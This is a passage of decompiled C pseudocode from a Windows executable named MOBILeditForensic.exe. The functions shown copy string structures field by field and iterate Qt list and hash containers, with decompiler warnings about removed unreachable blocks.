          uVar9 = (**(code **)(*plVar5 + 8))(plVar5);
        }
      }
    }
    uVar9 = CONCAT71((int7)(uVar9 >> 8),1);
  }
  return uVar9;
}


/* [VA: 0x1404130b0 | MOBILeditForensic.exe.c:667740] */
undefined4 * FUN_1404130b0(undefined4 *param_1,undefined4 *param_2)

{
  undefined8 uVar1;
  
  *param_1 = *param_2;
  param_1[1] = param_2[1];
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(param_2 + 2);
  *(undefined8 *)(param_1 + 4) = *(undefined8 *)(param_2 + 4);
  *(undefined8 *)(param_1 + 6) = *(undefined8 *)(param_2 + 6);
  *(undefined8 *)(param_1 + 8) = 0;
  *(undefined8 *)(param_1 + 10) = 0;
  *(undefined8 *)(param_1 + 0xc) = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  uVar1 = *(undefined8 *)(param_2 + 10);
  *(undefined8 *)(param_1 + 8) = *(undefined8 *)(param_2 + 8);
  *(undefined8 *)(param_1 + 10) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0xe);
  *(undefined8 *)(param_1 + 0xc) = *(undefined8 *)(param_2 + 0xc);
  *(undefined8 *)(param_1 + 0xe) = uVar1;
  *(undefined8 *)(param_2 + 0xe) = 0xf;
  *(undefined8 *)(param_2 + 0xc) = 0;
  *(undefined1 *)(param_2 + 8) = 0;
  *(undefined8 *)(param_1 + 0x10) = 0;
  *(undefined8 *)(param_1 + 0x12) = 0;
  *(undefined8 *)(param_1 + 0x14) = 0;
  *(undefined8 *)(param_1 + 0x16) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x12);
  *(undefined8 *)(param_1 + 0x10) = *(undefined8 *)(param_2 + 0x10);
  *(undefined8 *)(param_1 + 0x12) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x16);
  *(undefined8 *)(param_1 + 0x14) = *(undefined8 *)(param_2 + 0x14);
  *(undefined8 *)(param_1 + 0x16) = uVar1;
  *(undefined8 *)(param_2 + 0x16) = 0xf;
  *(undefined8 *)(param_2 + 0x14) = 0;
  *(undefined1 *)(param_2 + 0x10) = 0;
  *(undefined8 *)(param_1 + 0x18) = 0;
  *(undefined8 *)(param_1 + 0x1a) = 0;
  *(undefined8 *)(param_1 + 0x1c) = 0;
  *(undefined8 *)(param_1 + 0x1e) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x1a);
  *(undefined8 *)(param_1 + 0x18) = *(undefined8 *)(param_2 + 0x18);
  *(undefined8 *)(param_1 + 0x1a) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x1e);
  *(undefined8 *)(param_1 + 0x1c) = *(undefined8 *)(param_2 + 0x1c);
  *(undefined8 *)(param_1 + 0x1e) = uVar1;
  *(undefined8 *)(param_2 + 0x1e) = 0xf;
  *(undefined8 *)(param_2 + 0x1c) = 0;
  *(undefined1 *)(param_2 + 0x18) = 0;
  *(undefined8 *)(param_1 + 0x20) = 0;
  *(undefined8 *)(param_1 + 0x22) = 0;
  *(undefined8 *)(param_1 + 0x24) = 0;
  *(undefined8 *)(param_1 + 0x26) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x22);
  *(undefined8 *)(param_1 + 0x20) = *(undefined8 *)(param_2 + 0x20);
  *(undefined8 *)(param_1 + 0x22) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x26);
  *(undefined8 *)(param_1 + 0x24) = *(undefined8 *)(param_2 + 0x24);
  *(undefined8 *)(param_1 + 0x26) = uVar1;
  *(undefined8 *)(param_2 + 0x26) = 0xf;
  *(undefined8 *)(param_2 + 0x24) = 0;
  *(undefined1 *)(param_2 + 0x20) = 0;
  *(undefined8 *)(param_1 + 0x28) = 0;
  *(undefined8 *)(param_1 + 0x2a) = 0;
  *(undefined8 *)(param_1 + 0x2c) = 0;
  *(undefined8 *)(param_1 + 0x2e) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x2a);
  *(undefined8 *)(param_1 + 0x28) = *(undefined8 *)(param_2 + 0x28);
  *(undefined8 *)(param_1 + 0x2a) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x2e);
  *(undefined8 *)(param_1 + 0x2c) = *(undefined8 *)(param_2 + 0x2c);
  *(undefined8 *)(param_1 + 0x2e) = uVar1;
  *(undefined8 *)(param_2 + 0x2e) = 0xf;
  *(undefined8 *)(param_2 + 0x2c) = 0;
  *(undefined1 *)(param_2 + 0x28) = 0;
  *(undefined8 *)(param_1 + 0x30) = 0;
  *(undefined8 *)(param_1 + 0x32) = 0;
  *(undefined8 *)(param_1 + 0x34) = 0;
  *(undefined8 *)(param_1 + 0x36) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x32);
  *(undefined8 *)(param_1 + 0x30) = *(undefined8 *)(param_2 + 0x30);
  *(undefined8 *)(param_1 + 0x32) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x36);
  *(undefined8 *)(param_1 + 0x34) = *(undefined8 *)(param_2 + 0x34);
  *(undefined8 *)(param_1 + 0x36) = uVar1;
  *(undefined8 *)(param_2 + 0x36) = 0xf;
  *(undefined8 *)(param_2 + 0x34) = 0;
  *(undefined1 *)(param_2 + 0x30) = 0;
  *(undefined8 *)(param_1 + 0x38) = 0;
  *(undefined8 *)(param_1 + 0x3a) = 0;
  *(undefined8 *)(param_1 + 0x3c) = 0;
  *(undefined8 *)(param_1 + 0x3e) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x3a);
  *(undefined8 *)(param_1 + 0x38) = *(undefined8 *)(param_2 + 0x38);
  *(undefined8 *)(param_1 + 0x3a) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x3e);
  *(undefined8 *)(param_1 + 0x3c) = *(undefined8 *)(param_2 + 0x3c);
  *(undefined8 *)(param_1 + 0x3e) = uVar1;
  *(undefined8 *)(param_2 + 0x3e) = 0xf;
  *(undefined8 *)(param_2 + 0x3c) = 0;
  *(undefined1 *)(param_2 + 0x38) = 0;
  *(undefined8 *)(param_1 + 0x40) = 0;
  *(undefined8 *)(param_1 + 0x42) = 0;
  *(undefined8 *)(param_1 + 0x44) = 0;
  *(undefined8 *)(param_1 + 0x46) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x42);
  *(undefined8 *)(param_1 + 0x40) = *(undefined8 *)(param_2 + 0x40);
  *(undefined8 *)(param_1 + 0x42) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x46);
  *(undefined8 *)(param_1 + 0x44) = *(undefined8 *)(param_2 + 0x44);
  *(undefined8 *)(param_1 + 0x46) = uVar1;
  *(undefined8 *)(param_2 + 0x46) = 0xf;
  *(undefined8 *)(param_2 + 0x44) = 0;
  *(undefined1 *)(param_2 + 0x40) = 0;
  *(undefined8 *)(param_1 + 0x48) = 0;
  *(undefined8 *)(param_1 + 0x4a) = 0;
  *(undefined8 *)(param_1 + 0x4c) = 0;
  *(undefined8 *)(param_1 + 0x4e) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x4a);
  *(undefined8 *)(param_1 + 0x48) = *(undefined8 *)(param_2 + 0x48);
  *(undefined8 *)(param_1 + 0x4a) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x4e);
  *(undefined8 *)(param_1 + 0x4c) = *(undefined8 *)(param_2 + 0x4c);
  *(undefined8 *)(param_1 + 0x4e) = uVar1;
  *(undefined8 *)(param_2 + 0x4e) = 0xf;
  *(undefined8 *)(param_2 + 0x4c) = 0;
  *(undefined1 *)(param_2 + 0x48) = 0;
  *(undefined8 *)(param_1 + 0x50) = 0;
  *(undefined8 *)(param_1 + 0x52) = 0;
  *(undefined8 *)(param_1 + 0x54) = 0;
  *(undefined8 *)(param_1 + 0x56) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x52);
  *(undefined8 *)(param_1 + 0x50) = *(undefined8 *)(param_2 + 0x50);
  *(undefined8 *)(param_1 + 0x52) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x56);
  *(undefined8 *)(param_1 + 0x54) = *(undefined8 *)(param_2 + 0x54);
  *(undefined8 *)(param_1 + 0x56) = uVar1;
  *(undefined8 *)(param_2 + 0x56) = 0xf;
  *(undefined8 *)(param_2 + 0x54) = 0;
  *(undefined1 *)(param_2 + 0x50) = 0;
  *(undefined8 *)(param_1 + 0x58) = 0;
  *(undefined8 *)(param_1 + 0x5a) = 0;
  *(undefined8 *)(param_1 + 0x5c) = 0;
  *(undefined8 *)(param_1 + 0x5e) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x5a);
  *(undefined8 *)(param_1 + 0x58) = *(undefined8 *)(param_2 + 0x58);
  *(undefined8 *)(param_1 + 0x5a) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x5e);
  *(undefined8 *)(param_1 + 0x5c) = *(undefined8 *)(param_2 + 0x5c);
  *(undefined8 *)(param_1 + 0x5e) = uVar1;
  *(undefined8 *)(param_2 + 0x5e) = 0xf;
  *(undefined8 *)(param_2 + 0x5c) = 0;
  *(undefined1 *)(param_2 + 0x58) = 0;
  *(undefined8 *)(param_1 + 0x60) = 0;
  *(undefined8 *)(param_1 + 0x62) = 0;
  *(undefined8 *)(param_1 + 100) = 0;
  *(undefined8 *)(param_1 + 0x66) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x62);
  *(undefined8 *)(param_1 + 0x60) = *(undefined8 *)(param_2 + 0x60);
  *(undefined8 *)(param_1 + 0x62) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x66);
  *(undefined8 *)(param_1 + 100) = *(undefined8 *)(param_2 + 100);
  *(undefined8 *)(param_1 + 0x66) = uVar1;
  *(undefined8 *)(param_2 + 100) = 0;
  *(undefined8 *)(param_2 + 0x66) = 0xf;
  *(undefined1 *)(param_2 + 0x60) = 0;
  return param_1;
}


/* [VA: 0x140413410 | MOBILeditForensic.exe.c:667911] */
undefined4 * FUN_140413410(undefined4 *param_1)

{
  undefined8 local_1a8;
  undefined8 local_1a0;
  undefined8 local_198;
  undefined8 local_190;
  undefined8 local_188;
  undefined8 uStack_180;
  undefined8 local_178;
  undefined8 uStack_170;
  undefined8 local_168;
  undefined8 uStack_160;
  undefined8 local_158;
  undefined8 uStack_150;
  undefined8 local_148;
  undefined8 uStack_140;
  undefined8 local_138;
  undefined8 uStack_130;
  undefined8 local_128;
  undefined8 uStack_120;
  undefined8 local_118;
  undefined8 uStack_110;
  undefined8 local_108;
  undefined8 uStack_100;
  undefined8 local_f8;
  undefined8 uStack_f0;
  undefined8 local_e8;
  undefined8 uStack_e0;
  undefined8 local_d8;
  undefined8 uStack_d0;
  undefined8 local_c8;
  undefined8 uStack_c0;
  undefined8 local_b8;
  undefined8 uStack_b0;
  undefined8 local_a8;
  undefined8 uStack_a0;
  undefined8 local_98;
  undefined8 uStack_90;
  undefined8 local_88;
  undefined8 uStack_80;
  undefined8 local_78;
  undefined8 uStack_70;
  undefined8 local_68;
  undefined8 uStack_60;
  undefined8 local_58;
  undefined8 uStack_50;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 uStack_30;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  undefined8 uStack_10;
  
  local_178 = 0;
  uStack_170 = 0xf;
  local_158 = 0;
  uStack_150 = 0xf;
  local_138 = 0;
  uStack_130 = 0xf;
  local_1a0 = 0;
  local_198 = 0;
  local_190 = 0;
  local_1a8 = 0;
  uStack_180 = 0;
  local_188 = 0;
  uStack_160 = 0;
  local_168 = 0;
  uStack_140 = 0;
  local_148 = 0;
  uStack_120 = 0;
  local_128 = 0;
  uStack_100 = 0;
  local_108 = 0;
  uStack_e0 = 0;
  local_e8 = 0;
  uStack_c0 = 0;
  local_c8 = 0;
  uStack_a0 = 0;
  local_a8 = 0;
  uStack_80 = 0;
  local_88 = 0;
  uStack_60 = 0;
  local_68 = 0;
  uStack_40 = 0;
  local_48 = 0;
  uStack_20 = 0;
  local_28 = 0;
  local_118 = 0;
  uStack_110 = 0xf;
  local_f8 = 0;
  uStack_f0 = 0xf;
  local_d8 = 0;
  uStack_d0 = 0xf;
  local_b8 = 0;
  uStack_b0 = 0xf;
  local_98 = 0;
  uStack_90 = 0xf;
  local_78 = 0;
  uStack_70 = 0xf;
  local_58 = 0;
  uStack_50 = 0xf;
  local_38 = 0;
  uStack_30 = 0xf;
  local_18 = 0;
  uStack_10 = 0xf;
  FUN_1404130b0(param_1,(undefined4 *)&local_1a8);
  FUN_1403a0ce0((longlong)&local_1a8);
  return param_1;
}



// WARNING: Removing unreachable block (ram,0x0001404137b2)
// WARNING: Removing unreachable block (ram,0x000140413743)
// WARNING: Removing unreachable block (ram,0x0001404136d0)
// WARNING: Removing unreachable block (ram,0x000140413660)
// WARNING: Removing unreachable block (ram,0x000140413674)
// WARNING: Removing unreachable block (ram,0x00014041368d)
// WARNING: Removing unreachable block (ram,0x0001404136e3)
// WARNING: Removing unreachable block (ram,0x0001404136fc)
// WARNING: Removing unreachable block (ram,0x000140413756)
// WARNING: Removing unreachable block (ram,0x00014041376f)
// WARNING: Removing unreachable block (ram,0x0001404137c5)
// WARNING: Removing unreachable block (ram,0x0001404137de)


/* [VA: 0x140419f10 | MOBILeditForensic.exe.c:673405] */
void FUN_140419f10(longlong *param_1,undefined4 param_2,QListData *param_3,undefined8 param_4,
                  QListData *param_5)

{
  int *piVar1;
  QHashData *pQVar2;
  int iVar3;
  QHashData *pQVar4;
  longlong lVar5;
  QListData *this;
  bool bVar6;
  uint uVar7;
  longlong *plVar8;
  undefined8 *puVar9;
  void **ppvVar10;
  void **ppvVar11;
  longlong *plVar12;
  QString *pQVar13;
  QHashData *pQVar14;
  QHashData *pQVar15;
  QHashData *local_b8;
  undefined8 local_b0;
  QListData local_a8 [8];
  undefined8 local_a0;
  longlong *local_98;
  QString local_90 [8];
  QDateTime local_88 [8];
  QDateTime local_80 [8];
  QDateTime local_78 [16];
  QByteArray local_68 [16];
  void *local_58 [2];
  undefined1 local_48 [8];
  longlong *local_40;
  
  plVar8 = FUN_140418d70((longlong)param_1,&local_a0);
  plVar8 = (longlong *)FUN_14019fd10(plVar8);
  this = param_5;
  local_b0 = (longlong *)CONCAT44(local_b0._4_4_,param_2);
  puVar9 = (undefined8 *)FUN_140bbbdf0(plVar8,local_48,(int *)&local_b0,param_3,param_4,param_5,0);
  FUN_1401191c0((longlong *)*puVar9);
  if (local_40 != (longlong *)0x0) {
    LOCK();
    plVar8 = local_40 + 1;
    lVar5 = *plVar8;
    *(int *)plVar8 = (int)*plVar8 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*local_40)(local_40);
      LOCK();
      piVar1 = (int *)((longlong)local_40 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*local_40 + 8))(local_40);
      }
    }
  }
  plVar8 = local_98;
  if (local_98 != (longlong *)0x0) {
    LOCK();
    plVar12 = local_98 + 1;
    lVar5 = *plVar12;
    *(int *)plVar12 = (int)*plVar12 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*local_98)(local_98);
      LOCK();
      piVar1 = (int *)((longlong)plVar8 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar8 + 8))(plVar8);
      }
    }
  }
  if (this == (QListData *)0x0) {
    return;
  }
  bVar6 = QListData::isEmpty(this);
  pQVar15 = (QHashData *)shared_null_exref;
  if (bVar6) {
    return;
  }
  local_b8 = (QHashData *)shared_null_exref;
  if (1 < **(uint **)this) {
    FUN_14015c320(this,*(int *)(*(longlong *)this + 4));
  }
  ppvVar10 = QListData::begin(this);
  if (1 < **(uint **)this) {
    FUN_14015c320(this,*(int *)(*(longlong *)this + 4));
  }
  ppvVar11 = QListData::end(this);
  do {
    if (ppvVar10 == ppvVar11) {
      local_b0._4_4_ = (undefined4)((ulonglong)local_b0 >> 0x20);
      local_b0 = (longlong *)CONCAT44(local_b0._4_4_,param_2);
      FUN_140109840(local_a8,param_3);
      FUN_140419020(param_1,(longlong *)&param_5,(int *)&local_b0,(longlong *)&local_b8);
      FUN_14010aaa0((undefined8 *)local_a8);
      if (*(int *)(pQVar15 + 0x10) != 0) {
        if (*(int *)(pQVar15 + 0x10) == -1) {
          return;
        }
        LOCK();
        pQVar14 = pQVar15 + 0x10;
        iVar3 = *(int *)pQVar14;
        *(int *)pQVar14 = *(int *)pQVar14 + -1;
        UNLOCK();
        if (iVar3 != 1) {
          return;
        }
      }
      QHashData::free_helper(pQVar15,FUN_1403edd10);
      return;
    }
    plVar8 = *ppvVar10;
    local_b0 = plVar8;
    plVar12 = FUN_140418d70((longlong)param_1,&local_a0);
    plVar12 = (longlong *)FUN_14019fd10(plVar12);
    pQVar13 = (QString *)FUN_140bbb500(plVar12,local_90,plVar8,'\x01');
    pQVar14 = pQVar15;
    pQVar4 = local_b8;
    if (1 < *(uint *)(pQVar15 + 0x10)) {
      pQVar14 = QHashData::detach_helper(pQVar15,FUN_140418430,FUN_1403edd10,0x38,8);
      pQVar4 = pQVar14;
      if (*(int *)(pQVar15 + 0x10) == 0) {
LAB_14041a0fa:
        QHashData::free_helper(pQVar15,FUN_1403edd10);
      }
      else if (*(int *)(pQVar15 + 0x10) != -1) {
        LOCK();
        pQVar2 = pQVar15 + 0x10;
        iVar3 = *(int *)pQVar2;
        *(int *)pQVar2 = *(int *)pQVar2 + -1;
        UNLOCK();
        if (iVar3 == 1) goto LAB_14041a0fa;
      }
    }
    local_b8 = pQVar4;
    uVar7 = qHash(pQVar13,*(uint *)(pQVar14 + 0x24));
    if (*(uint *)(pQVar14 + 0x20) == 0) {
      pQVar15 = (QHashData *)&local_b8;
    }
    else {
      pQVar15 = (QHashData *)
                (*(longlong *)(pQVar14 + 8) +
                ((ulonglong)uVar7 % (ulonglong)*(uint *)(pQVar14 + 0x20)) * 8);
      pQVar4 = *(QHashData **)pQVar15;
      while ((pQVar4 != pQVar14 &&
             ((uVar7 != *(uint *)(pQVar4 + 8) ||
              (bVar6 = operator==(pQVar13,(QString *)(pQVar4 + 0x10)), !bVar6))))) {
        pQVar15 = *(QHashData **)pQVar15;
        pQVar4 = *(QHashData **)pQVar15;
      }
    }
    pQVar4 = *(QHashData **)pQVar15;
    if (pQVar4 == pQVar14) {
      if (*(int *)(pQVar14 + 0x20) <= *(int *)(pQVar14 + 0x14)) {
        QHashData::rehash(pQVar14,*(short *)(pQVar14 + 0x1e) + 1);
        if (*(uint *)(pQVar14 + 0x20) == 0) {
          pQVar15 = (QHashData *)&local_b8;
        }
        else {
          pQVar15 = (QHashData *)
                    (*(longlong *)(pQVar14 + 8) +
                    ((ulonglong)uVar7 % (ulonglong)*(uint *)(pQVar14 + 0x20)) * 8);
          pQVar4 = *(QHashData **)pQVar15;
          while ((pQVar4 != pQVar14 &&
                 ((uVar7 != *(uint *)(pQVar4 + 8) ||
                  (bVar6 = operator==(pQVar13,(QString *)(pQVar4 + 0x10)), !bVar6))))) {
            pQVar15 = *(QHashData **)pQVar15;
            pQVar4 = *(QHashData **)pQVar15;
          }
        }
      }
      pQVar14 = QHashData::allocateNode(pQVar14,8);
      *(QHashData **)pQVar14 = *(QHashData **)pQVar15;
      *(uint *)(pQVar14 + 8) = uVar7;
      QString::QString((QString *)(pQVar14 + 0x10),pQVar13);
      *(longlong *)(pQVar14 + 0x18) = *local_b0;
      *(int *)(pQVar14 + 0x20) = (int)local_b0[1];
      *(longlong *)(pQVar14 + 0x28) = 0;
      *(longlong *)(pQVar14 + 0x30) = 0;
      if (local_b0[3] != 0) {
        LOCK();
        piVar1 = (int *)(local_b0[3] + 8);
        *piVar1 = *piVar1 + 1;
        UNLOCK();
      }
      *(longlong *)(pQVar14 + 0x28) = local_b0[2];
      *(longlong *)(pQVar14 + 0x30) = local_b0[3];
      *(QHashData **)pQVar15 = pQVar14;
      *(int *)(local_b8 + 0x14) = *(int *)(local_b8 + 0x14) + 1;
      pQVar14 = local_b8;
    }
    else {
      *(longlong *)(pQVar4 + 0x18) = *local_b0;
      *(int *)(pQVar4 + 0x20) = (int)local_b0[1];
      if (local_b0[3] != 0) {
        LOCK();
        piVar1 = (int *)(local_b0[3] + 8);
        *piVar1 = *piVar1 + 1;
        UNLOCK();
      }
      lVar5 = local_b0[3];
      *(longlong *)(pQVar4 + 0x28) = local_b0[2];
      plVar8 = *(longlong **)(pQVar4 + 0x30);
      *(longlong *)(pQVar4 + 0x30) = lVar5;
      if (plVar8 != (longlong *)0x0) {
        LOCK();
        plVar12 = plVar8 + 1;
        lVar5 = *plVar12;
        *(int *)plVar12 = (int)*plVar12 + -1;
        UNLOCK();
        if ((int)lVar5 == 1) {
          (**(code **)*plVar8)(plVar8);
          LOCK();
          piVar1 = (int *)((longlong)plVar8 + 0xc);
          iVar3 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar3 == 1) {
            (**(code **)(*plVar8 + 8))(plVar8);
          }
        }
      }
    }
    FUN_14014ff90(local_58,local_58,*(longlong **)((longlong)local_58[0] + 8));
    thunk_FUN_140e3676c(local_58[0]);
    QByteArray::~QByteArray(local_68);
    QDateTime::~QDateTime(local_78);
    QDateTime::~QDateTime(local_80);
    QDateTime::~QDateTime(local_88);
    QString::~QString(local_90);
    plVar8 = local_98;
    if (local_98 != (longlong *)0x0) {
      LOCK();
      plVar12 = local_98 + 1;
      lVar5 = *plVar12;
      *(int *)plVar12 = (int)*plVar12 + -1;
      UNLOCK();
      if ((int)lVar5 == 1) {
        (**(code **)*local_98)(local_98);
        LOCK();
        piVar1 = (int *)((longlong)plVar8 + 0xc);
        iVar3 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar3 == 1) {
          (**(code **)(*plVar8 + 8))(plVar8);
        }
      }
    }
    ppvVar10 = ppvVar10 + 1;
    pQVar15 = pQVar14;
  } while( true );
}


/* [VA: 0x14041a3c0 | MOBILeditForensic.exe.c:673667] */
longlong * FUN_14041a3c0(longlong *param_1,longlong *param_2)

{
  int *piVar1;
  int iVar2;
  longlong lVar3;
  int iVar4;
  QString *pQVar5;
  QListData *pQVar6;
  void **ppvVar7;
  void **ppvVar8;
  longlong *plVar9;
  longlong *plVar10;
  longlong *plVar11;
  void *pvVar12;
  longlong *plVar13;
  bool bVar14;
  QListData local_res20 [8];
  Data *local_e8;
  Data *local_e0;
  undefined4 local_d8;
  longlong *local_d0;
  longlong *local_c8;
  ulonglong local_b8;
  QString local_a8 [8];
  QDateTime local_a0 [8];
  QDateTime local_98 [8];
  QDateTime local_90 [16];
  QByteArray local_80 [8];
  char local_78;
  void *local_70 [3];
  void *local_58;
  ulonglong local_40;
  
  local_d8 = 0;
  local_e0 = (Data *)shared_null_exref;
  local_e8 = (Data *)shared_null_exref;
  pQVar5 = (QString *)QString::fromStdString((basic_string<> *)&local_d0);
  pQVar6 = FUN_140596ab0(local_res20,pQVar5);
  FUN_140419f10(param_1,0,pQVar6,&local_e0,(QListData *)&local_e8);
  FUN_14010aaa0((undefined8 *)local_res20);
  QString::~QString((QString *)&local_d0);
  *param_2 = 0;
  param_2[1] = 0;
  param_2[2] = 0;
  local_d8 = 1;
  if (1 < *(uint *)local_e0) {
    FUN_14040fa50((QListData *)&local_e0,*(uint *)(local_e0 + 4));
  }
  ppvVar7 = QListData::begin((QListData *)&local_e0);
  if (1 < *(uint *)local_e0) {
    FUN_14040fa50((QListData *)&local_e0,*(uint *)(local_e0 + 4));
  }
  ppvVar8 = QListData::end((QListData *)&local_e0);
  for (; ppvVar7 != ppvVar8; ppvVar7 = ppvVar7 + 1) {
    if (*(char *)((longlong)*ppvVar7 + 0x30) == '\0') {
      plVar9 = (longlong *)QString::toStdString((QString *)((longlong)*ppvVar7 + 8));
      plVar11 = (longlong *)param_2[1];
      if (plVar11 == (longlong *)param_2[2]) {
        FUN_1403cb970(param_2,plVar11,plVar9);
      }
      else {
        *plVar11 = 0;
        plVar11[1] = 0;
        plVar11[2] = 0;
        plVar11[3] = 0;
        lVar3 = plVar9[1];
        *plVar11 = *plVar9;
        plVar11[1] = lVar3;
        lVar3 = plVar9[3];
        plVar11[2] = plVar9[2];
        plVar11[3] = lVar3;
        plVar9[2] = 0;
        plVar9[3] = 0xf;
        *(undefined1 *)plVar9 = 0;
        param_2[1] = param_2[1] + 0x20;
      }
      if (0xf < local_b8) {
        plVar11 = local_d0;
        if ((0xfff < local_b8 + 1) &&
           (plVar11 = (longlong *)local_d0[-1],
           0x1f < (ulonglong)((longlong)local_d0 + (-8 - (longlong)plVar11)))) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        thunk_FUN_140e3676c(plVar11);
      }
    }
  }
  if (1 < *(uint *)local_e8) {
    FUN_14015c320((QListData *)&local_e8,*(uint *)(local_e8 + 4));
  }
  ppvVar7 = QListData::begin((QListData *)&local_e8);
  if (1 < *(uint *)local_e8) {
    FUN_14015c320((QListData *)&local_e8,*(uint *)(local_e8 + 4));
  }
  ppvVar8 = QListData::end((QListData *)&local_e8);
  for (; ppvVar7 != ppvVar8; ppvVar7 = ppvVar7 + 1) {
    plVar9 = (longlong *)0x0;
    plVar11 = *ppvVar7;
    lVar3 = param_1[2];
    local_d0 = plVar9;
    if (lVar3 != 0) {
      iVar2 = *(int *)(lVar3 + 8);
      do {
        if (iVar2 == 0) goto LAB_14041a614;
        LOCK();
        iVar4 = *(int *)(lVar3 + 8);
        bVar14 = iVar2 == iVar4;
        if (bVar14) {
          *(int *)(lVar3 + 8) = iVar2 + 1;
          iVar4 = iVar2;
        }
        UNLOCK();
        iVar2 = iVar4;
      } while (!bVar14);
      local_d0 = (longlong *)param_1[1];
      plVar9 = (longlong *)param_1[2];
    }
    if (plVar9 == (longlong *)0x0) {
LAB_14041a614:
      plVar13 = plVar9 + 1;
      local_c8 = plVar9;
      if (plVar9 != (longlong *)0x0) goto LAB_14041a625;
    }
    else {
      plVar13 = plVar9 + 1;
      LOCK();
      *(int *)plVar13 = (int)*plVar13 + 1;
      UNLOCK();
LAB_14041a625:
      LOCK();
      lVar3 = *plVar13;
      *(int *)plVar13 = (int)*plVar13 + -1;
      UNLOCK();
      local_c8 = plVar9;
      if ((int)lVar3 == 1) {
        (**(code **)*plVar9)(plVar9);
        LOCK();
        piVar1 = (int *)((longlong)plVar9 + 0xc);
        iVar2 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar2 == 1) {
          (**(code **)(*plVar9 + 8))(plVar9);
        }
      }
    }
    plVar10 = (longlong *)FUN_14019fd10((longlong *)&local_d0);
    FUN_140bbb500(plVar10,local_a8,plVar11,'\x01');
    if (plVar9 != (longlong *)0x0) {
      LOCK();
      lVar3 = *plVar13;
      *(int *)plVar13 = (int)*plVar13 + -1;
      UNLOCK();
      if ((int)lVar3 == 1) {
        (**(code **)*plVar9)(plVar9);
        LOCK();
        piVar1 = (int *)((longlong)plVar9 + 0xc);
        iVar2 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar2 == 1) {
          (**(code **)(*plVar9 + 8))(plVar9);
        }
      }
    }
    if (local_78 == '\0') {
      plVar9 = (longlong *)QString::toStdString(local_a8);
      plVar11 = (longlong *)param_2[1];
      if (plVar11 == (longlong *)param_2[2]) {
        FUN_1403cb970(param_2,plVar11,plVar9);
      }
      else {
        *plVar11 = 0;
        plVar11[1] = 0;
        plVar11[2] = 0;
        plVar11[3] = 0;
        lVar3 = plVar9[1];
        *plVar11 = *plVar9;
        plVar11[1] = lVar3;
        lVar3 = plVar9[3];
        plVar11[2] = plVar9[2];
        plVar11[3] = lVar3;
        plVar9[2] = 0;
        plVar9[3] = 0xf;
        *(undefined1 *)plVar9 = 0;
        param_2[1] = param_2[1] + 0x20;
      }
      if (0xf < local_40) {
        pvVar12 = local_58;
        if ((0xfff < local_40 + 1) &&
           (pvVar12 = *(void **)((longlong)local_58 + -8),
           0x1f < (ulonglong)((longlong)local_58 + (-8 - (longlong)pvVar12)))) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        thunk_FUN_140e3676c(pvVar12);
      }
    }
    FUN_14014ff90(local_70,local_70,*(longlong **)((longlong)local_70[0] + 8));
    thunk_FUN_140e3676c(local_70[0]);
    QByteArray::~QByteArray(local_80);
    QDateTime::~QDateTime(local_90);
    QDateTime::~QDateTime(local_98);
    QDateTime::~QDateTime(local_a0);
    QString::~QString(local_a8);
  }
  if (*(int *)local_e8 != 0) {
    if (*(int *)local_e8 == -1) goto LAB_14041a803;
    LOCK();
    iVar2 = *(int *)local_e8;
    *(int *)local_e8 = *(int *)local_e8 + -1;
    UNLOCK();
    if (iVar2 != 1) goto LAB_14041a803;
  }
  FUN_14015be10(&local_e8,local_e8);
LAB_14041a803:
  if (*(int *)local_e0 != 0) {
    if (*(int *)local_e0 == -1) {
      return param_2;
    }
    LOCK();
    iVar2 = *(int *)local_e0;
    *(int *)local_e0 = *(int *)local_e0 + -1;
    UNLOCK();
    if (iVar2 != 1) {
      return param_2;
    }
  }
  FUN_14040f310(&local_e0,local_e0);
  return param_2;
}


/* [VA: 0x14041a850 | MOBILeditForensic.exe.c:673903] */
longlong * FUN_14041a850(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  int *piVar1;
  int iVar2;
  undefined4 uVar3;
  undefined8 uVar4;
  void *pvVar5;
  bool bVar6;
  bool bVar7;
  undefined8 ****ppppuVar8;
  ulonglong uVar9;
  char ****ppppcVar10;
  byte bVar11;
  bool bVar12;
  QString *pQVar13;
  QListData *pQVar14;
